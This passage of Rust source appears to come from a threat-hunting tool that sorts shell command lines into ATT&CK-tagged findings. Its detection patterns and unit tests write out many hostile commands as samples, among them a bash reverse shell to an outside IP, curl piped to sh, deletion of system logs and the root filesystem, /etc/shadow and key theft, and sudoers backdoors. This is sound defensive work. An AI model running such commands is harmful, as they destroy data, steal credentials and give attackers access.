                    "command-directory-enumeration",
                    DISCOVERY,
                    Level::Medium,
                    "T1087.002",
                    DISC,
                    "Command enumerates a directory service",
                    VALIDATE_AD,
                ),
                "psexec" | "wmiexec" | "smbexec" | "atexec" | "dcomexec" | "mmcexec" => (
                    "command-remote-execution-tool",
                    LATERAL,
                    Level::Critical,
                    "T1021.002",
                    LAT,
                    "Command runs code on another host over SMB or WMI",
                    VALIDATE_LATERAL,
                ),
                "evil-winrm" => (
                    "command-winrm-session",
                    LATERAL,
                    Level::High,
                    "T1021.006",
                    LAT,
                    "Command opens a WinRM session to another host",
                    VALIDATE_LATERAL,
                ),
                "crackmapexec" | "cme" | "nxc" | "netexec" => match protocol {
                    "winrm" => (
                        "command-winrm-session",
                        LATERAL,
                        Level::High,
                        "T1021.006",
                        LAT,
                        "Command tries WinRM logons on other hosts",
                        VALIDATE_LATERAL,
                    ),
                    "ldap" => (
                        "command-directory-enumeration",
                        DISCOVERY,
                        Level::High,
                        "T1087.002",
                        DISC,
                        "Command enumerates a directory service",
                        VALIDATE_AD,
                    ),
                    _ => (
                        "command-smb-lateral-movement",
                        LATERAL,
                        Level::High,
                        "T1021.002",
                        LAT,
                        "Command tries logons or commands on other hosts over SMB",
                        VALIDATE_LATERAL,
                    ),
                },
                "smbclient" | "smbmap" | "smbget" => (
                    "command-smb-access",
                    LATERAL,
                    Level::Medium,
                    "T1021.002",
                    LAT,
                    "Command reads or writes a share on another host",
                    VALIDATE_LATERAL,
                ),
                "nmap" | "masscan" | "zmap" | "rustscan" | "naabu" => (
                    "command-network-scan",
                    DISCOVERY,
                    Level::High,
                    "T1046",
                    DISC,
                    "Command scans the network for services",
                    "Find what was scanned and what answered; look for connections to those hosts afterwards",
                ),
                _ => continue,
            };
        let laps = lower.contains("ms-mcs-admpwd") || lower.contains("mslaps-password") || lower.contains("laps");
        let spn = lower.contains("serviceprincipalname");
        let (level, why) = match (id, laps, spn) {
            ("command-directory-enumeration", true, _) => {
                (Level::High, format!("`{name}` queries the directory for LAPS passwords"))
            }
            ("command-directory-enumeration", _, true) => (
                Level::High,
                format!(
                    "`{name}` queries the directory for accounts with service principal names (Kerberoasting targets)"
                ),
            ),
            _ => match title.strip_prefix("Command runs a ") {
                Some(kind) => (level, format!("`{name}` is a {kind}")),
                None => (level, format!("`{name}` {}", title.trim_start_matches("Command "))),
            },
        };
        out.push(hit(id, category, level, Confidence::Medium, technique, tactic, title, why, validate));
    }
    if (lower.contains("sysvol") || lower.contains("groups.xml") || lower.contains("cpassword"))
        && !out.iter().any(|h| h.id.contains("sysvol") || h.id.contains("gpp"))
    {
        out.push(hit(
            "command-sysvol-password-search",
            CREDENTIAL_ACCESS,
            Level::High,
            Confidence::Medium,
            "T1552.006",
            CRED,
            "Command works on SYSVOL policy files that can hold passwords",
            "the command names SYSVOL, Groups.xml or cpassword".into(),
            VALIDATE_AD,
        ));
    }
    if lower.contains("mount")
        && (lower.contains("-t cifs") || lower.contains("mount.cifs") || lower.contains("-t smbfs"))
    {
        out.push(hit(
            "command-smb-access",
            LATERAL,
            Level::Medium,
            Confidence::Medium,
            "T1021.002",
            LAT,
            "Command mounts a share of another host",
            "a CIFS share is mounted".into(),
            VALIDATE_LATERAL,
        ));
    }
}

/// Java compiled or run from a place anyone can write: the usual way to run a one-off class
/// against an application server (credential-store dumpers, deserialization payloads).
fn java_from_temp(segments: &[Segment], out: &mut Vec<Hit>) {
    let mut in_temp = false;
    for segment in segments {
        let name = segment.name();
        if name == "cd" {
            in_temp = operands(segment).next().is_some_and(starts_with_temp);
            continue;
        }
        if !["java", "javac", "jar", "jshell"].contains(&name.as_str()) {
            continue;
        }
        let args = segment.args();
        let temp_arg = args.iter().any(|w| w.split([':', '=']).any(starts_with_temp));
        let relative = in_temp && args.iter().any(|w| !w.starts_with('-') && !w.starts_with('/'));
        if temp_arg || relative {
            out.push(hit(
                "command-java-from-temp",
                EXECUTION,
                Level::High,
                Confidence::Medium,
                "T1059",
                EXEC,
                "Command compiles or runs Java code from a temporary directory",
                format!("`{name}` works on classes or sources in a world-writable directory"),
                VALIDATE_EXEC,
            ));
        }
    }
}

/// Looking for other people's keys and histories: what is done after getting in, to find the
/// way to the next host.
fn secret_hunting(segments: &[Segment], out: &mut Vec<Hit>) {
    const KEY_NAMES: [&str; 12] = [
        "id_rsa",
        "id_dsa",
        "id_ecdsa",
        "id_ed25519",
        "id_*",
        "*.pem",
        "*.key",
        "*.ppk",
        "*.kdbx",
        "*.keytab",
        "authorized_keys",
        "credentials",
    ];
    // The names `find` tests for may stand in a group, `\( -name a -o -name b \)`, which is
    // read as segments of its own: they are looked for in the whole line.
    if segments.iter().any(|s| s.name() == "find") {
        let words: Vec<&str> = segments.iter().flat_map(|s| s.words.iter().map(String::as_str)).collect();
        let wanted: Vec<&str> = words
            .windows(2)
            .filter(|w| ["-name", "-iname", "-path", "-wholename"].contains(&w[0]))
            .map(|w| w[1])
            .filter(|pattern| KEY_NAMES.contains(&file_name(pattern)))
            .collect();
        if !wanted.is_empty() {
            out.push(hit(
                "command-key-search",
                CREDENTIAL_ACCESS,
                Level::High,
                Confidence::Medium,
                "T1552.004",
                CRED,
                "Command searches the host for keys and credentials",
                format!("`find` looks for files named {}", wanted.join(", ")),
                VALIDATE_KEYS,
            ));
        }
    }
    for segment in segments {
        let name = segment.name();
        if READERS.contains(&name.as_str()) {
            let histories: Vec<String> = operands(segment).map(path_of).filter(|p| is_history_path(p)).collect();
            // One's own history is read all the time; several at once, or everyone's, is a harvest.
            if histories.len() > 1 || histories.iter().any(|p| p.contains('*')) {
                out.push(hit(
                    "command-history-harvest",
                    CREDENTIAL_ACCESS,
                    Level::High,
                    Confidence::Medium,
                    "T1552.003",
                    CRED,
                    "Command reads the shell histories of several accounts",
                    format!("`{name}` is given {}", histories.join(", ")),
                    VALIDATE_KEYS,
                ));
            }
        }
    }
}

/// Everything the command line does that is worth a finding, the most severe first. One
/// finding per id: a line that deletes two logs is one log destruction.
pub fn classify(command: &str) -> Vec<Hit> {
    let segments = segments(command);
    if segments.is_empty() {
        return Vec::new();
    }
    let flat = segments.iter().flat_map(|s| s.words.iter().map(String::as_str)).collect::<Vec<_>>().join(" ");
    let mut out = Vec::new();
    anti_forensics(&segments, &mut out);
    credential_access(&segments, &mut out);
    privilege(&segments, &mut out);
    directory_and_lateral(&segments, &flat, &mut out);
    java_from_temp(&segments, &mut out);
    secret_hunting(&segments, &mut out);
    if crate::hunt_checks::port_probe(&flat) {
        out.push(hit(
            "command-port-probe",
            DISCOVERY,
            Level::Medium,
            Confidence::Medium,
            "T1046",
            DISC,
            "Command tests whether a port on another host answers",
            "something is written to /dev/tcp or /dev/udp and nothing is read back: a test of whether the port \
             is open, done with the shell alone"
                .into(),
            "Find what was probed and what answered; look for connections to those hosts afterwards",
        ));
    }
    // The persistence hunter's reasons, as findings of their own.
    if let Some(why) = suspicious_command(command) {
        let (id, category, level, technique, tactic, title, validate): (&str, &str, Level, &str, &str, &str, &str) =
            match why {
                "reverse-shell tooling" => (
                    "command-reverse-shell",
                    EXECUTION,
                    Level::Critical,
                    "T1059.004",
                    EXEC,
                    "Command opens a reverse shell",
                    VALIDATE_EXEC,
                ),
                "downloads and executes code" => (
                    "command-download-execute",
                    EXECUTION,
                    Level::High,
                    "T1105",
                    "Command and Control",
                    "Command downloads code and runs it",
                    VALIDATE_EXEC,
                ),
                "decodes an encoded payload" => (
                    "command-encoded-payload",
                    ENCODED,
                    Level::High,
                    "T1140",
                    EVASION,
                    "Command decodes an encoded payload",
                    VALIDATE_ENCODED,
                ),
                "inline interpreter with network or encoded code" => (
                    "command-inline-payload",
                    ENCODED,
                    Level::High,
                    "T1059",
                    EXEC,
                    "Command gives an interpreter network or encoded code inline",
                    VALIDATE_ENCODED,
                ),
                "runs from a world-writable or temporary directory" => (
                    "command-runs-from-temp",
                    EXECUTION,
                    Level::Medium,
                    "T1059",
                    EXEC,
                    "Command runs a program from a temporary directory",
                    VALIDATE_EXEC,
                ),
                "runs from a hidden path" => (
                    "command-runs-hidden-path",
                    EXECUTION,
                    Level::Medium,
                    "T1564.001",
                    EVASION,
                    "Command runs a program from a hidden path",
                    VALIDATE_EXEC,
                ),
                _ => (
                    "command-suspicious",
                    EXECUTION,
                    Level::Medium,
                    "T1059",
                    EXEC,
                    "Command looks suspicious",
                    VALIDATE_EXEC,
                ),
            };
        // A decoded payload given straight to an interpreter is execution, not just decoding.
        let piped_to_shell = id == "command-encoded-payload"
            && segments.windows(2).any(|w| w[1].piped && is_interpreter(w[1].command().unwrap_or("")));
        let level = if piped_to_shell { Level::Critical } else { level };
        let why =
            if piped_to_shell { format!("{why}, and its output is piped to an interpreter") } else { why.to_string() };
        out.push(hit(id, category, level, Confidence::Medium, technique, tactic, title, why, validate));
    }
    out.sort_by(|a, b| b.level.cmp(&a.level).then(a.id.cmp(b.id)));
    out.dedup_by(|later, first| later.id == first.id);
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ids(command: &str) -> Vec<&'static str> {
        classify(command).into_iter().map(|h| h.id).collect()
    }

    fn level(command: &str) -> Option<Level> {
        classify(command).first().map(|h| h.level)
    }

    #[test]
    fn log_destruction_is_critical() {
        for command in [
            "sudo find /var -type f -delete",
            "find /var/log -name '*.log' -exec rm {} \\;",
            "rm -rf /var/log",
            "rm -f /var/log/auth.log /var/log/secure",
            "sudo shred -u /var/log/wtmp",
            "> /var/log/auth.log",
            "cat /dev/null > /var/log/messages",
            "truncate -s 0 /var/log/syslog",
            "sh -c 'rm -rf /var/log/*'",
            "rm -rf --no-preserve-root /",
        ] {
            assert_eq!(level(command), Some(Level::Critical), "{command}: {:?}", classify(command));
        }
        assert_eq!(ids("sudo find /var -type f -delete"), ["command-system-destruction"]);
        assert_eq!(ids("find /var/log -type f -delete"), ["command-log-destruction"]);
    }

    #[test]
    fn ordinary_cleanup_is_not_log_destruction() {
        for command in [
            "find . -name '*.pyc' -delete",
            "find /tmp -mtime +7 -delete",
            "rm -rf build/",
            "rm /tmp/x.log",
            "find /var/log -name '*.gz' -mtime +30",
            "ls -la /var/log",
            "tail -f /var/log/syslog",
            "echo done >> /var/log/myapp.log",
            "touch /var/run/app.pid",
            "history | grep ssh",
            "systemctl restart rsyslog",
            "chmod 755 /usr/local/bin/tool",
            "chmod u+x script.sh",
            "grep -r TODO src/",
            "cat /etc/passwd",
            "ssh-keygen -t ed25519",
            "cat ~/.ssh/id_ed25519.pub",
            "openssl x509 -in server.crt -text",
            "java -jar /opt/app/app.jar",
            "useradd --help",
        ] {
            assert_eq!(ids(command), Vec::<&str>::new(), "{command}");
        }
    }

    #[test]
    fn history_tampering() {
        assert_eq!(ids("history -c"), ["command-history-cleared"]);
        assert_eq!(ids("rm ~/.bash_history"), ["command-history-cleared"]);
        assert_eq!(ids("cat /dev/null > ~/.bash_history"), ["command-history-cleared"]);
        assert_eq!(ids("unset HISTFILE"), ["command-history-disabled"]);
        assert_eq!(ids("export HISTFILE=/dev/null"), ["command-history-disabled"]);
        assert_eq!(ids("HISTSIZE=0"), ["command-history-disabled"]);
        assert_eq!(ids("set +o history"), ["command-history-disabled"]);
        assert_eq!(ids("ln -sf /dev/null ~/.bash_history"), ["command-history-disabled"]);
        assert_eq!(ids("touch -r /bin/ls /tmp/.x"), ["command-timestomp"]);
        assert_eq!(ids("systemctl stop auditd"), ["command-logging-impaired"]);
        assert_eq!(ids("auditctl -e 0"), ["command-logging-impaired"]);
        assert_eq!(ids("setenforce 0"), ["command-logging-impaired"]);
    }

    #[test]
    fn keys_and_credential_stores() {
        assert_eq!(ids("cat /root/.ssh/id_rsa"), ["command-private-key-access"]);
        assert_eq!(ids("head /etc/ssl/private/server.key"), ["command-private-key-access"]);
        assert_eq!(ids("base64 /etc/pki/tls/private/localhost.key"), ["command-private-key-access"]);
        assert_eq!(ids("scp /opt/app/conf/keystore.jks user@203.0.113.9:/tmp/"), ["command-private-key-access"]);
        assert_eq!(ids("sudo cat /etc/shadow"), ["command-credential-store-access"]);
        assert_eq!(ids("cat /opt/wildfly/standalone/configuration/app.cs.store"), ["command-credential-store-access"]);
        assert_eq!(ids("cp ~/.aws/credentials /tmp/c"), ["command-credential-store-access"]);
        assert_eq!(ids("grep -ri password /opt/app/conf"), ["command-credential-search"]);
        assert_eq!(ids("grep -r cpassword /mnt/sysvol/corp.example/Policies"), ["command-sysvol-password-search"]);
        assert_eq!(ids("gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw"), ["command-gpp-password-decrypt"]);
        assert_eq!(ids("visudo"), Vec::<&str>::new());
        assert_eq!(ids("vim /etc/sudoers"), Vec::<&str>::new());
    }

    #[test]
    fn privilege_changes() {
        assert_eq!(level("chmod u+s /tmp/sh"), Some(Level::Critical));
        assert_eq!(ids("chmod 4755 /usr/local/bin/helper"), ["command-setuid-bit"]);
        assert_eq!(level("chmod 4755 /usr/local/bin/helper"), Some(Level::High));
        assert_eq!(ids("chmod g+s,o+rx /srv/x"), ["command-setuid-bit"]);
        assert_eq!(ids("setcap cap_setuid+ep /usr/bin/python3"), ["command-file-capability"]);
        assert_eq!(ids("echo 'bob ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers"), ["command-sudoers-write"]);
        assert_eq!(ids("echo x | sudo tee /etc/sudoers.d/90-bob"), ["command-sudoers-write"]);
        assert_eq!(ids("echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys"), ["command-authorized-key-added"]);
        assert_eq!(ids("useradd -o -u 0 -g 0 support"), ["command-uid0-account"]);
        assert_eq!(ids("usermod -aG sudo bob"), ["command-admin-group-membership"]);
        assert_eq!(ids("useradd deploy"), ["command-account-created"]);
        assert_eq!(ids("chown root:root /tmp/sh"), ["command-root-ownership"]);
    }

    #[test]
    fn directory_kerberos_and_lateral_tools() {
        assert_eq!(ids("GetUserSPNs.py corp.example/svc:pw -dc-ip 10.0.0.1 -request"), ["command-kerberoasting"]);
        assert_eq!(ids("impacket-GetNPUsers corp.example/ -usersfile u.txt"), ["command-asrep-roasting"]);
        assert_eq!(ids("ldapsearch -x -H ldap://10.0.0.1 -b dc=corp,dc=example"), ["command-directory-enumeration"]);
        assert_eq!(level("ldapsearch -x -b dc=corp '(servicePrincipalName=*)'"), Some(Level::High));
        assert_eq!(level("ldapsearch -x -b dc=corp ms-Mcs-AdmPwd"), Some(Level::High));
        assert_eq!(ids("python3 secretsdump.py corp/admin@10.0.0.1"), ["command-domain-credential-dump"]);
        assert_eq!(ids("nxc winrm 10.0.0.0/24 -u a -p b"), ["command-winrm-session"]);
        assert_eq!(ids("crackmapexec smb 10.0.0.0/24 -u a -p b"), ["command-smb-lateral-movement"]);
        assert_eq!(ids("evil-winrm -i 10.0.0.5 -u admin"), ["command-winrm-session"]);
        assert_eq!(ids("psexec.py corp/admin@10.0.0.5"), ["command-remote-execution-tool"]);
        assert_eq!(ids("hashcat -m 13100 tgs.txt rockyou.txt"), ["command-kerberos-ticket-cracking"]);
        assert_eq!(ids("nmap -sV 10.0.0.0/24"), ["command-network-scan"]);
        assert_eq!(level("nmap -sV 10.0.0.0/24"), Some(Level::High));
        assert_eq!(
            ids("mount -t cifs //10.0.0.1/SYSVOL /mnt/sysvol"),
            ["command-sysvol-password-search", "command-smb-access"]
        );
    }

    #[test]
    fn housekeeping_and_port_tests_are_not_called_attacks() {
        // Retention: only old files go.
        let retention = "find /var/log/app/archive -type f -mmin +2880 -exec rm -f {} +";
        assert_eq!(ids(retention), ["command-log-retention"]);
        assert_eq!(level(retention), Some(Level::Low));
        assert_eq!(ids("find /var/log/app -name '*.log' -mtime +2 -type f -delete"), ["command-log-retention"]);
        assert_eq!(level("find /var/log -type f -delete"), Some(Level::Critical));
        assert_eq!(level("find /var/log -mmin +5 -delete"), Some(Level::Critical), "minutes old is not retention");
        // The directory the shell is in is not the root.
        assert_eq!(ids("rm -rf *"), Vec::<&str>::new());
        assert_eq!(ids("rm -rf /*"), ["command-system-destruction"]);
        // A port test writes and reads nothing back.
        let probe = "timeout 5 bash -c \"echo > /dev/tcp/192.0.2.8/25\" && echo REACHABLE || echo BLOCKED";
        assert_eq!(ids(probe), ["command-port-probe"]);
        assert_eq!(
            ids("for x in 192.0.2.8:443; do timeout 3 bash -c \"echo >/dev/tcp/$h/$p\" 2>/dev/null && echo OK; done"),
            ["command-port-probe"]
        );
        assert_eq!(ids("bash -i >& /dev/tcp/198.51.100.7/4444 0>&1"), ["command-reverse-shell"]);
        assert_eq!(ids("exec 5<>/dev/tcp/198.51.100.7/80"), ["command-reverse-shell"]);
    }

    #[test]
    fn looking_for_keys_and_histories() {
        assert_eq!(
            ids("find /root /home /opt -maxdepth 4 ( -name id_* -o -name *.pem -o -name authorized_keys )"),
            ["command-key-search"]
        );
        assert_eq!(ids("find /etc -name '*.conf'"), Vec::<&str>::new());
        assert_eq!(ids("cat /root/.bash_history /home/*/.bash_history"), ["command-history-harvest"]);
        assert_eq!(ids("cat ~/.bash_history"), Vec::<&str>::new());
    }

    #[test]
    fn execution_and_encoding() {
        assert_eq!(level("echo aGk= | base64 -d | bash"), Some(Level::Critical));
        assert_eq!(ids("base64 -d payload.b64 > /tmp/x"), ["command-encoded-payload"]);
        assert_eq!(ids("curl -s http://198.51.100.7/a.sh | sh"), ["command-download-execute"]);
        assert_eq!(ids("bash -i >& /dev/tcp/198.51.100.7/4444 0>&1"), ["command-reverse-shell"]);
        assert_eq!(ids("cd /tmp; javac ReadStore.java; java ReadStore"), ["command-java-from-temp"]);
        assert_eq!(ids("java -cp /tmp:/opt/app/lib/x.jar Dump"), ["command-java-from-temp"]);
        assert_eq!(ids("/tmp/.x/run"), ["command-runs-from-temp"]);
    }

    #[test]
    fn hostile_text_never_panics() {
        for command in [
            "",
            " ",
            ">",
            ">>",
            "> >",
            "a=",
            "chmod",
            "find",
            "rm",
            "$(",
            "'\"",
            "| | |",
            "\u{0}\u{1b}[31m",
            &"a;".repeat(5000),
        ] {
            let _ = classify(command);
        }
    }
}
